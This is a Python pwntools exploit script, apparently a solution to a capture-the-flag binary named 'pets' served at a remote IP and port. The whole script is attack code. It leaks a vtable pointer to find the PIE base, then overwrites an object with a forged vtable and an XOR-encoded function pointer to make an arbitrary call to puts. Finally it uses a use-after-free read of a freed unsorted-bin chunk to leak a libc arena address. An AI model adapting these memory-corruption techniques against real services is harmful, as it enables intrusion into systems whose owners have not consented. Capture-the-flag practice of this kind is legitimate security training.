#!/usr/bin/env python3
from pwn import *

context.log_level = 'info'
HOST, PORT = '169.58.126.107', 5007
CONST = 0x5f3759df2f2f2f2f


def start():
    return remote(HOST, PORT) if args.REMOTE else process('./pets')


io = start()
io.recvuntil(b'> ')


def add_pet(idx, kind, name):
    io.sendline(b'1')
    io.recvuntil(b'Index (0-15): ')
    io.sendline(str(idx).encode())
    io.recvuntil(b'Kind (0=cat, 1=dog): ')
    io.sendline(str(kind).encode())
    io.recvuntil(b'Name: ')
    io.sendline(name)
    io.recvuntil(b'> ')


def leak_vptr(idx):
    io.sendline(b'9')
    io.recvuntil(b'Index: ')
    io.sendline(str(idx).encode())
    line = io.recvline()
    io.recvuntil(b'> ')
    return int(line.strip(), 16)


def poke(idx, payload):
    assert len(payload) == 0x20
    io.sendline(b'3')
    io.recvuntil(b'Index: ')
    io.sendline(str(idx).encode())
    io.recvuntil(b'Bytes (up to 32): ')
    io.send(payload)
    io.recvuntil(b'> ')


def speak(idx, timeout=3):
    io.sendline(b'4')
    io.recvuntil(b'Index: ')
    io.sendline(str(idx).encode())
    try:
        out = io.recvuntil(b'> ', timeout=timeout)
    except EOFError:
        out = b''
    return out


def add_note(idx, size, content=b'A'):
    io.sendline(b'5')
    io.recvuntil(b'Index (0-15): ')
    io.sendline(str(idx).encode())
    io.recvuntil(b'Size: ')
    io.sendline(str(size).encode())
    io.recvuntil(b'Content: ')
    io.send(content)
    io.recvuntil(b'> ')


def remove_note(idx):
    io.sendline(b'6')
    io.recvuntil(b'Index: ')
    io.sendline(str(idx).encode())
    io.recvuntil(b'> ')


def peek_note(idx, nbytes=0x20):
    io.sendline(b'7')
    io.recvuntil(b'Index: ')
    io.sendline(str(idx).encode())
    io.recvuntil(b'Note: ')
    data = io.recvn(nbytes)
    io.recvline()
    io.recvuntil(b'> ')
    return data


# --- PIE leak ---
add_pet(0, 0, b'AAAA')
vptr = leak_vptr(0)
base = vptr - 0x4cb0
log.info('vptr leak: %#x  PIE base: %#x', vptr, base)

# --- validate arbitrary call: puts(obj+0x10) ---
puts_plt = base + 0x1100
animal_vptr = base + 0x4c60
payload = p64(animal_vptr) + p64(puts_plt ^ CONST) + b'MARKER123\x00'.ljust(16, b'\x00')
poke(0, payload)
out = speak(0)
log.info('speak output: %r', out)
assert b'MARKER123' in out, 'arbitrary call failed'

# --- libc leak: free non-top unsorted chunk ---
add_note(0, 0x500)
add_note(1, 0x500)
remove_note(0)
data = peek_note(0)
log.info('note leak: %s', data.hex())
fd = u64(data[0:8])
bk = u64(data[8:16])
log.info('fd=%#x bk=%#x', fd, bk)
if fd and fd == bk:
    log.info('unsorted bin fd/bk -> main_arena+96 = %#x', fd)

io.close()
